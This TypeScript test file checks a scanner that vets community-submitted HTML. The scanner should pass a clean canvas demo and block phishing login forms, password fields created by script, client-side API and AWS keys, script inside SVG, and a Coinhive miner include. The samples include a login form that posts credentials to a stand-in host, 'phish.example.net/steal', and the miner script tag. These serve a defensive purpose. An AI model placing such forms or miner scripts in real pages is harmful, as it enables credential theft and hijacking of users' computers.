import assert from 'node:assert/strict';
import test from 'node:test';
import { runHtmlSafetyChecks } from '../../shared/html-community-safety.ts';

function encode(text: string): Uint8Array {
  return new TextEncoder().encode(text);
}

test('runHtmlSafetyChecks passes clean interactive HTML with high autoScore', () => {
  const html = `<!doctype html>
<html>
<head><title>Orbital Visualizer</title></head>
<body>
  <canvas id="scene" width="800" height="600"></canvas>
  <button id="play">Start Simulation</button>
  <script>
    const btn = document.getElementById('play');
    btn.addEventListener('click', () => { btn.textContent = 'Running'; });
  </script>
</body>
</html>`;
  const result = runHtmlSafetyChecks({
    entryPath: 'index.html',
    files: [{ path: 'index.html', bytes: encode(html) }],
  });
  assert.equal(result.preflight.ok, true);
  assert.equal(result.preflight.blockers?.length ?? 0, 0);
  assert.ok(result.preflight.autoScore >= 75, `expected score >= 75, got ${result.preflight.autoScore}`);
});

test('runHtmlSafetyChecks blocks static password inputs and external login forms', () => {
  const html = `<!doctype html><html><body><form action="https://phish.example.net/steal" method="post"><input type="email"><input type="password"><button>Sign in</button></form></body></html>`;
  const result = runHtmlSafetyChecks({
    entryPath: 'index.html',
    files: [{ path: 'index.html', bytes: encode(html) }],
  });
  assert.equal(result.preflight.ok, false);
  assert.ok(result.preflight.blockers?.some((b) => /password|credential|phishing|form/i.test(b)));
});

test('runHtmlSafetyChecks blocks AST-detected dynamic JS password field creation', () => {
  const html = `<!doctype html><html><body><div id="app">Login portal</div><script src="./app.js"></script></body></html>`;
  const dynamicJs = `
    const f = document.createElement('input');
    f.setAttribute('type', 'password');
    document.body.appendChild(f);
  `;
  const result = runHtmlSafetyChecks({
    entryPath: 'index.html',
    files: [
      { path: 'index.html', bytes: encode(html) },
      { path: 'app.js', bytes: encode(dynamicJs) },
    ],
  });
  assert.equal(result.preflight.ok, false);
  assert.ok(result.preflight.blockers?.some((b) => /password|credential|AST|phishing/i.test(b)));

  const propAssignJs = `const el = document.createElement('input'); el.type = 'password';`;
  const result2 = runHtmlSafetyChecks({
    entryPath: 'index.html',
    files: [
      { path: 'index.html', bytes: encode(html) },
      { path: 'app.js', bytes: encode(propAssignJs) },
    ],
  });
  assert.equal(result2.preflight.ok, false);
});

test('runHtmlSafetyChecks blocks leaked API keys and private keys in client code', () => {
  const html = `<!doctype html><html><body><h1>Demo App</h1><script>const k = "sk-proj-1234567890abcdef1234567890abcdef";</script></body></html>`;
  const result = runHtmlSafetyChecks({
    entryPath: 'index.html',
    files: [{ path: 'index.html', bytes: encode(html) }],
  });
  assert.equal(result.preflight.ok, false);
  assert.ok(result.preflight.blockers?.some((b) => /secret|key|credential|token/i.test(b)));

  const awsJs = `export const KEY = "AKIAIOSFODNN7EXAMPLE";`;
  const resultAws = runHtmlSafetyChecks({
    entryPath: 'index.html',
    files: [
      { path: 'index.html', bytes: encode('<!doctype html><html><body><h1>App</h1><script src="./cfg.js"></script></body></html>') },
      { path: 'cfg.js', bytes: encode(awsJs) },
    ],
  });
  assert.equal(resultAws.preflight.ok, false);
});

test('runHtmlSafetyChecks blocks SVG script injection and crypto miners', () => {
  const svg = `<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>`;
  const svgRes = runHtmlSafetyChecks({
    entryPath: 'index.html',
    files: [
      { path: 'index.html', bytes: encode('<!doctype html><html><body><img src="./icon.svg"></body></html>') },
      { path: 'icon.svg', bytes: encode(svg) },
    ],
  });
  assert.equal(svgRes.preflight.ok, false);

  const minerHtml = `<!doctype html><html><body><p>Miner test</p><script src="https://coinhive.com/lib/coinhive.min.js"></script></body></html>`;
  const minerRes = runHtmlSafetyChecks({
    entryPath: 'index.html',
    files: [{ path: 'index.html', bytes: encode(minerHtml) }],
  });
  assert.equal(minerRes.preflight.ok, false);
});

test('text rules inspect both boundary sizes and retained text formats', () => {
  const files = ['a.js', 'b.js', 'notes.md', 'data.csv', 'site.webmanifest', 'README'].map((path, i) => ({
    path, bytes: encode(' '.repeat(i < 2 ? 1_500_000 + i : 32)),
  }));
  const inspected: string[] = [];
  runHtmlSafetyChecks({
    entryPath: 'index.html', files,
    extraRules: [{ id: 'coverage', check(ctx) { inspected.push(...ctx.textFiles.keys()); return []; } }],
  });
  assert.deepEqual(inspected, files.map(file => file.path));
});

test('form destination policy applies to scripts and preserves local forms', () => {
  const check = (script: string) => runHtmlSafetyChecks({
    entryPath: 'index.html',
    files: [{ path: 'index.html', bytes: encode(
      `<!doctype html><html><body><form id="survey"><input name="answer"></form><script>${script}</script></body></html>`,
    ) }],
  }).preflight;
  for (const statement of [
    'survey.action = "https://example.org/results";',
    'survey.setAttribute("action", "https://example.org/results");',
  ]) {
    assert.equal(check(statement).blockers?.length, 1);
  }
  assert.equal(check('survey.action = "./results";').ok, true);
  const pending = check('survey.action = destination;');
  assert.equal(pending.ok, false);
  assert.equal(pending.blockers, undefined);
});
